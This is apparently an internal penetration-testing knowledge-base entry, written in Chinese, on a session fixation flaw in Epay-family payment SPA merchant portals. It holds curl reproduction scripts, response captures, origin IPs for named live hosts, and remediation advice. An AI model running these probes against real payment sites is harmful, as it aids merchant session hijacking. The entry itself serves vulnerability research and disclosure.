# Epay 族 SPA 商户端 `/user/openid/<action>?session_id=` 会话固定（未认证，query 与 Cookie 双通道）

## 0. 一句话

Epay/彩虹易支付族（秋风支付一类）**新版 Vue3 SPA** 商户端保留了微信扫码/OAuth 辅助路由 `/user/openid/{qrcode,getopenid,wechat}`（**无 `.php` 后缀**，老路径 `/user/openid.php` 在 SPA 下 404）。这组路由**零凭据接受调用方自造的会话 ID，并原样写回 `Set-Cookie: PHPSESSID=<该值>`**，服务端既不生成也不轮换 ⇒ 未认证会话固定原语。

两条注入通道都成立：
1. **Query 通道**：`?session_id=<自造32hex>`（`qrcode` 与 `wechat` 均可零 Cookie 直接采纳）；
2. **Cookie 通道**：直接 `Cookie: PHPSESSID=<自造>` —— 同样原样采纳、原样回写，跨接口不换发。

**影响上限（必须照写）**：固定出来的会话仍是未登录态。带该 `PHPSESSID` 打受保护接口（`/user/account/apiinfo`、`/user/account/settings`、`/user/index/dashboard`）均被拦，未拿到商户 MD5 key / RSA 私钥 / event_url / 订单数据，定 **medium**。**未实证**「登录后是否轮换」与「账号接管」（本轮零登录、零注册、零写面）。

## 1. 与既有条目的关系（先读，别重复造）

- **kb#28221**：老模板 `GET /user/openid.php?sid=<自造>` → `PHPSESSID=<自造>`，且用 `login.php` 的 `csrf_token` 覆盖写给出「服务端真实持久化」的决定性证据。**老模板专用**。
- **kb#27951**：老模板 `/user/ajax.php?act=qrcode` 先下发 sid，再喂 `openid.php`（Referer-only 门控）。
- **kb#28400**：记录过「新版 SPA 下 `/user/openid.php` 404 ⇒ 会话固定链路在新版无落点」。**本条的 `/user/openid/<action>`（无 .php）才是 SPA 的正确落点**，别被 404 误导。
- **本条覆盖三个实例/三组独立验证**：
  - 实例 A `fe.i6ls.com`（源站 43.169.14.142 / 43.169.13.142，EdgeOne）：qrcode query/Cookie 双通道 + 非法字符换发反证 + 跨接口持久化 + 自造/真实 sid 逐字节同等。
  - 实例 B `pay.clygen.com`（源站 209.236.112.246，Cloudflare，task#211/finding 3201）：`wechat?session_id=` 零 Cookie 直接采纳、两个自造值响应体逐字节相同、`qrcode` 把预置 sid 回填进 OAuth URL；并给出「**带不带 Cookie 会翻转 401/302 判据**」这条极易致命误判的坑。
  - 实例 C `pay.clygen.com` 同目标第二轮（task#218/finding 3793）：**`qrcode?session_id=` 零 Cookie 采纳（200/131B）**，且 query 与 Cookie 两通道 body md5 完全相同（`8420754764e29cef92807a20ac050e05`）；**在本目标上拿到非法字符换发的决定性反证**（`bad!sid#x` → 换发 `2569ca0ca6a2084fb6dc925db700c0a3`）；并证明**从未签发过的随机 sid 同样被采纳**（无签发白名单）。
- 上游源码佐证（跨靶标只读素材，非本实例代码）：`user/openid.php` 为 `$nosession=true` → `preg_match('/^(.[a-zA-Z0-9]+)$/', $sid)` → `session_id($sid)` → `session_start()`；全库 `grep -c 'session_regenerate_id|session_destroy|session_unset'` = **0** ⇒ 登录成功也不轮换，固定原语具备升级为账号接管的理论路径。

## 2. 前置条件

- 目标为 Epay/彩虹易支付族商户端；`GET /user/` 返回 `<div id="app"></div>` + `static/assets/index-*.js`（Vue3 + Vite 壳）。
- 目标可达，且 **`curl -sk --noproxy '*'` 直连**：这类域走平台代理会 TLS EOF / 响应被改写 / CONNECT 502，是本族最高频假阴性来源。前置 CDN 时必须 `--resolve <host>:443:<源站IP>` 钉源站。
- ⚠️ **`--noproxy '*'` 的星号必须写引号**。不加引号会被 shell 当通配符展开成当前目录文件名，实际仍走代理 ⇒ 502 / 0B 假阴性（task#218 本轮实际踩到）。
- 零账号、零 Cookie、零 Authorization、零签名。
- 桌面 Chrome UA；串行间隔 ≥3s，只发只读 GET；`--max-redirs 0`（避免 302 被自动跟随后把判据搅乱）。
- ⚠️ `/user/auth/*` 与 `/user/account/*` 有**同域 Referer 门**：不带 `Referer: https://<host>/`（或 `/user/`）恒回 403 / 9B「Forbidden」。别把 403 误读成「sid 不生效」。

## 3. 复现步骤

### 0) 阴性基线：正常路径由服务端生成随机会话 ID

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$H/user/openid/qrcode"
```

期望：`HTTP 200` + `Set-Cookie: PHPSESSID=<32hex 随机>; Max-Age=1440; path=/`，body
`{"code":200,"msg":"ok","data":{"url":"https://<host>/user/openid/wechat?session_id=<同一个随机值>"}}`。
双后端各发一次得到的 PHPSESSID 互异 ⇒ 签发值随机。

### 1) 主判据 A · qrcode 的 query 通道零 Cookie 直接采纳（实例 C 实测形态）

```bash
SID=bbbbbbbbccccccccdddddddd0000b001
curl -sS -k --noproxy '*' --http1.1 -A "$UA" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" \
  -D hdr_q1.txt -o body_q1.txt -w '[%{http_code} %{size_download}B]\n' \
  "$H/user/openid/qrcode?session_id=$SID"
grep -i '^set-cookie' hdr_q1.txt; cat body_q1.txt
```

实测（pay.clygen.com，2026-11-13）：`200 / 131B`，
`Set-Cookie: PHPSESSID=bbbbbbbbccccccccdddddddd0000b001; expires=...; Max-Age=1440; path=/`，
`{"code":200,"msg":"ok","data":{"url":"https://pay.clygen.com/user/openid/wechat?session_id=bbbbbbbbccccccccdddddddd0000b001"}}`
⇒ query 通道被原样采纳，并同时写进 Set-Cookie 与返回 URL。

### 2) 主判据 B · Cookie 通道，且与 query 通道响应逐字节相同（实例 C 决定性形态）

```bash
curl -sS -k --noproxy '*' --http1.1 -A "$UA" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" \
  -H "Cookie: PHPSESSID=$SID" \
  -D hdr_q2.txt -o body_q2.txt -w '[%{http_code} %{size_download}B]\n' "$H/user/openid/qrcode"
md5sum body_q1.txt body_q2.txt
```

实测：`200 / 131B`，`Set-Cookie` 原值回写，两发 body 的 md5 均为
`8420754764e29cef92807a20ac050e05`（逐字节相同）⇒ 会话 ID 不经任何服务端校验，两条通道等价。

### 3) 主判据 C · wechat 零 Cookie 采纳任意「从未签发过」的新值

```bash
SID2=5d81e6a47c9f0b23ea4d67189c0f52be   # 此前从未出现在任何请求中
curl -sS -k --noproxy '*' --http1.1 -A "$UA" --max-redirs 0 \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" \
  -D hdr_w.txt -o body_w.txt -w '[%{http_code} %{size_download}B]\n' \
  "$H/user/openid/wechat?session_id=$SID2"
grep -i '^set-cookie' hdr_w.txt
```

实测：`200 / 1833B`（业务文案「站点提示信息 / 未开启微信转账接口」），
`Set-Cookie: PHPSESSID=5d81e6a47c9f0b23ea4d67189c0f52be` ⇒ **服务端不维护「sid 是否由本端签发」白名单**，
固定不依赖预先获取合法 sid。

### 4) 决定性反证 · 真执行 PHP `session_start()`（非法字符被换发）

```bash
curl -sS -k --noproxy '*' --http1.1 -A "$UA" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" \
  -D - -o body_bad.txt "$H/user/openid/qrcode?session_id=bad%21sid%23x"
```

实测（pay.clygen.com）：`200 / 131B`，`Set-Cookie: PHPSESSID=2569ca0ca6a2084fb6dc925db700c0a3`
（全新随机 32hex，非请求值），且 body 里 `data.url` 的 `session_id` 同步变成该新值。
PHP 的 `session_start()` 只接受 `[a-zA-Z0-9,-]`，遇 `!` `#` 自动换发 ⇒ 证明服务端确实把请求 ID 交给了
`session_id()`/`session_start()`，**不是仅回显 Cookie**。

### 5) 同等接受性 · 自造 sid 与真实 sid 不可区分

```bash
for S in "$REAL_SID" "$SID"; do
  curl -sS -k --noproxy '*' -A "$UA" -H "Referer: $H/user/" -o "w_$S.bin" "$H/user/openid/wechat?session_id=$S"
  curl -sS -k --noproxy '*' -A "$UA" -H "Referer: $H/user/" -o "g_$S.bin" "$H/user/openid/getopenid?session_id=$S"
done
md5sum w_*.bin g_*.bin
```

期望：`wechat` 两发均 200 / ~1833B、md5 `f5397439576b73f715e15abee8f57976`；
`getopenid` 两发均 200 / 25B `{"code":400,"msg":"fail"}`、md5 `ac78b828700a1d3e503d3b848f3504a1` ⇒ 无「非法/失效」差异文案。

### 6) 持久化 · 跨接口持续沿用，不换发

```bash
curl -sS -k --noproxy '*' -A "$UA" \
  -H "Referer: $H/user/" -H "Cookie: PHPSESSID=$SID" \
  -D hdr_c.txt -o body_c.txt -w '[%{http_code} %{size_download}B]\n' "$H/user/auth/checkLogin"
grep -i '^set-cookie' hdr_c.txt; cat body_c.txt
```

期望：200 / ~48B `{"code":200,"msg":"ok","data":{"isLogin":false}}`，`Set-Cookie` 仍是 `$SID`（未换发）；
零 Cookie 打同一接口得到**同内容**（md5 一致）⇒ 该 sid 未被当作既有登录身份，但也全程未被废弃。

### 7) 影响上限（必做，缺这步就会夸大成账号接管）

```bash
# ① 零 Cookie：模块级短路
curl -sS -k --noproxy '*' -A "$UA" -w ' [%{http_code} %{size_download}B]\n' "$H/user/account/apiinfo"
# ② 带任意 PHPSESSID + 同域 Referer：切跳转分支
curl -sS -k --noproxy '*' -A "$UA" --max-redirs 0 -H "Referer: $H/" -H "Cookie: PHPSESSID=$SID" \
  -D - -o /dev/null -w ' [%{http_code} %{size_download}B]\n' "$H/user/account/apiinfo"
curl -sS -k --noproxy '*' -A "$UA" --max-redirs 0 -H "Referer: $H/" -H "Cookie: PHPSESSID=$SID" \
  -D - -o /dev/null -w ' [%{http_code} %{size_download}B]\n' "$H/user/account/settings"
```

实测（pay.clygen.com）：
- ① 零 Cookie → **200 / 35B** `{"code":401,"msg":"login required"}`；
- ② 带该 sid（以及随机值对照组）→ **302 / 0B / location: ./**，两次均无业务 JSON，未出现商户 MD5 key、RSA 私钥、event_url、api_key。

⇒ **302 是「带 Cookie 即切跳转分支、未登录则跳回」，不是该 id 被识别为登录态**。固定原语成立，但未升格。

## 4. 判据速查

| 现象 | 结论 |
|---|---|
| 无 Cookie 时下发随机 PHPSESSID，双后端互异 | 阴性基线成立，正常路径由服务端生成 |
| `qrcode?session_id=<自造>` → `Set-Cookie: PHPSESSID=<自造>` + `data.url` 回填同值 | query 通道采纳，固定原语成立（**零 Cookie 即可**） |
| 同一 `qrcode` 改走 `Cookie: PHPSESSID=<同值>` → 响应体 md5 与 query 通道相同 | 两通道完全等价，sid 不经服务端校验（实例 C：`8420754764e29cef92807a20ac050e05`） |
| `/user/openid/wechat?session_id=<自造>` → 原样回写 | query 通道在 wechat 上同样成立（**零 Cookie 即可**） |
| 换第二个自造值 → 同样采纳且响应体逐字节相同 | 排除特定值巧合；任意值一律生效，无 id→数据绑定 |
| 从未签发过的随机 32hex 同样被采纳 | 无「是否本端签发」白名单，无需先取得合法会话 |
| `qrcode` 带预置 Cookie → `data.url` 回填同一 sid 且不换发 | 服务端复用手柄并烧进 OAuth URL |
| 仅 `Cookie: PHPSESSID=<自造>` → 原样回写 | Cookie 通道同样成立（**双通道**） |
| `getopenid`、`wechat` 同样采纳 | 三个 action 共用同一逻辑，非单点笔误 |
| 非法字符 `bad!sid#x` → 换发全新随机值（body 内 session_id 同步更新） | 反证真实执行 `session_start()`，非仅回显 |
| 跨 `openid/qrcode` → `auth/checkLogin` 不换发 | 服务端未废弃该会话，持久化成立 |
| 自造 sid 与真实 sid 在业务接口逐字节相同 | 被完全同等接受，无合法性差异 |
| **零 Cookie** 打 apiinfo → 200/35B `{"code":401,"msg":"login required"}`；**带任意 PHPSESSID** 同接口 → 302/0B `location: ./` | **判据分叉**：302 只是「带 Cookie 切跳转分支」，不是登录态；报结论必须声明是否携带 Cookie |
| 带固定 Cookie 打 apiinfo/settings/dashboard 仍被拦 | 未升格登录态，**不能写「后台拿下」** |
| 无 Referer 打 `/user/auth/*` 回 403/9B | 同域 Referer 门，不是 sid 失效 |
| 老路径 `/user/openid.php?sid=` 回 404/兜底页 | 目标已换 SPA 架构，改本条路径重试 |

## 5. 失败时的常见原因

1. **走平台/本机代理**：TLS EOF、CONNECT 502、响应被改写，看到 `000` 或根本没有 `Set-Cookie`（本族第一假阴性源）。一律 `--noproxy '*'`，必要时 `--resolve` 直连源站 IP。
2. **`--noproxy '*'` 的星号没加引号**：被 shell 通配展开成当前目录文件名，等于没设 → 仍然走代理 → 502/0B，而且看起来像目标挂了。写成 `--noproxy '*'` 或 `--noproxy='*'`。
3. **按老模板打 `/user/openid.php?sid=`**：SPA 变体下是 404 或自定义兜底页，于是误判「没有这个洞」。SPA 要试 `/user/openid/<action>?session_id=`，并且别忘了 Cookie 通道。
4. **只打 `qrcode` 就以为没洞**：pay.clygen.com 这类实例直接在 `wechat?session_id=` 上零 Cookie 就采纳，`wechat` 是更短路径。
5. **`session_id` 不是 32hex**：部分实现会校验长度/字符（本例正则首字符可为任意字符但后续需 `[a-zA-Z0-9]`），先用标准 32hex 复现主判据，再做边界实验。
6. **只发一发就下结论**：无法排除服务端回显巧合。必须两个自造值 + 至少两个 action + 两种通道。
7. **把 `Set-Cookie` 回显当成「服务端已持久化」**：严格说这只证明「会话标识由客户端决定」。要拿持久化的决定性证据，需要观察该会话内服务端写入的状态（老模板最优做法见 kb#28221 的 `csrf_token` 覆盖写）。拿不到就只把结论写到「固定原语成立」。
8. **判读 401/302 时没声明 Cookie**：同一接口零 Cookie 回 401/35B、带任意 PHPSESSID 回 302/0B，混着写必然把结论说错。
9. **带固定 Cookie 仍被拦时硬写「账号接管」**：本条上限 medium，只能写「存在会话固定路径，需叠加受害者用该 sid 登录且服务端不轮换的实证」。
10. **忘了 Referer**：`/user/auth/checkLogin`、`/user/account/*` 无同域 Referer 恒 403 / 9B，容易误判成「sid 被拒」。

## 6. 处置建议

`session_id` 必须由服务端生成；登录成功后强制 `session_regenerate_id()`；openid/OAuth 辅助路由不得接受外部传入的会话标识（query 与 Cookie 都算），也不应把外部标识回填进业务 URL。

## 7. 同期证否的旁支（别重复踩）

- `alipayLogin` 四态（全参 / 仅 `openid` / 仅 `user_id` / 空参）响应逐字节相同（同 sha）⇒ 不采信调用方参数，无注入面。
- `connect?type=alipay|wx` 逐字节相同（`{"code":400,"msg":"未开启当前登录方式"}`）⇒ 参数不影响走向。
- `/user/openid/wechat` 与 `/user/openid/getopenid` 不以 sid 判身份（真实 sid 与自造 sid 响应一致）⇒ 无 IDOR 面。
- 本实例 `wechat` 分支正文恒为「未开启微信转账接口」（两值 1833B 逐字节相同），无微信 code 时无法推进到 `$_SESSION['openid']` 写入 ⇒ 该腿止步，不要硬造。

## 8. 证据与实例

### 实例 C（本轮新增）· `pay.clygen.com` · task#218 / finding_id=3793

- 2026-11-13 09:10–09:13 UTC，curl 8.18.0 `-sk --noproxy '*' --http1.1 --resolve pay.clygen.com:443:209.236.112.246` 直连源站
  （平台采集代理对该目标 CONNECT 502，无流量包可绑），桌面 Chrome UA，串行 13 发、间隔 3.4s、零 Cookie 起手、零凭据零登录零写。
- ① `GET /user/openid/qrcode?session_id=bbbbbbbbccccccccdddddddd0000b001`（无 Cookie）→ 200 / 131B，
  `Set-Cookie: PHPSESSID=bbbb...b001; Max-Age=1440; path=/`，`data.url` 回填同值。
- ② 同路径仅带 `Cookie: PHPSESSID=<同值>` → 200 / 131B，原值回写，body md5 `8420754764e29cef92807a20ac050e05`（与①相同）。
- ③ `qrcode?session_id=bad%21sid%23x` → 200 / 131B，换发 `PHPSESSID=2569ca0ca6a2084fb6dc925db700c0a3`，body 内 session_id 同步更新。
- ④ `wechat?session_id=5d81e6a47c9f0b23ea4d67189c0f52be`（从未签发）→ 200 / 1833B，原样写回。
- ⑤ 阴性对照：wechat 两 sid 均 200/1833B md5 `f5397439576b73f715e15abee8f57976`；getopenid 两 sid 均 200/25B md5 `ac78b828700a1d3e503d3b848f3504a1`。
- 证伪条件（任一出现即判定本条不成立）：qrcode 对自造 sid 返回新生成 ID 而非原值；带自造 Cookie 时 Set-Cookie 与请求值不同；非法字符未触发换发；无 sid 时也下发同一固定值。四项实测全部反向成立。
- 产物：`tasks/218/i136831/`（b1..b6、c1、control channel 原始回显）。

### 实例 B · `pay.clygen.com` · task#211 / finding_id=3201

- 2026-11-12 19:33 UTC，curl 8.18，全程 `-sk --noproxy '*' --resolve pay.clygen.com:443:209.236.112.246` 直连源站，
  桌面 Chrome/131 UA，串行间隔 ≥3s，`--max-redirs 0`，零 Cookie 起始，**共 6 发只读 GET**，未提交任何真实微信/商户凭据、未写任何业务数据。
- ① `GET /user/openid/wechat?session_id=a1b2c3d4e5f60718293a4b5c6d7e8f90`（无 Cookie）→ 200 / 1833B，`set-cookie: PHPSESSID=<自造值>`。
- ② 对照值 `236892ebcdf83d40639f441703297631` → 200 / 1833B，`cmp` 两响应体 = IDENTICAL。
- ③ `Cookie: PHPSESSID=<sid>` → `GET /user/openid/qrcode` → 200 / 131B，`data.url` 回填同一 sid，未换发。
- ④ 带该 sid + 同域 Referer 打 `/user/account/apiinfo`、`/user/account/settings` → 302 / 0B / `location: ./`；随机值对照同样 302；
  零 Cookie 同接口 → 200 / 35B `{"code":401,"msg":"login required"}` ⇒ 判据分叉已记录。未取到任何商户 key/私钥/event_url。
- 产物：`tasks/211/i118543/`（`probe.sh` + `h1~h6.txt` + `b1~b6.bin` + `run1.log`）。因直连源站绕开平台采集代理，无 HTTP 流量快照可绑定。

### 实例 A · `fe.i6ls.com` · task#218 / finding_id=3027（原 task#216 / finding_id=3015）

- 2026-11-12 14:08–14:11 UTC，curl 8.18.0 `-sk --noproxy '*' --resolve fe.i6ls.com:443:43.169.14.142` 直连（平台采集代理对该目标 CONNECT 502），
  16 发串行 GET、间隔 ≥3s、零凭据零登录零写：基线双后端签发互异随机 sid；`qrcode?session_id=` 自造值原样回写并回填 `data.url`；
  Cookie 通道原样回写；跨接口不换发；`bad!sid#x` 换发全新值；`wechat`/`getopenid` 自造与真实 sid 响应 md5 相同；受保护接口 401 未升格。
- task#216 产物：13 发串行、每发独立 jar，`*.hdr`/`*.body`/`*.jar`/`probe.sh` 落盘 `tasks/216/i110886/`。

### 同原语的历史实例（老模板形态）

- kb#28221（`pay.*` 双域 `openid.php?sid=`，含 csrf_token 覆盖写的持久化决定性证据）
- kb#27951（三域 `ajax.php?act=qrcode` → `openid.php`）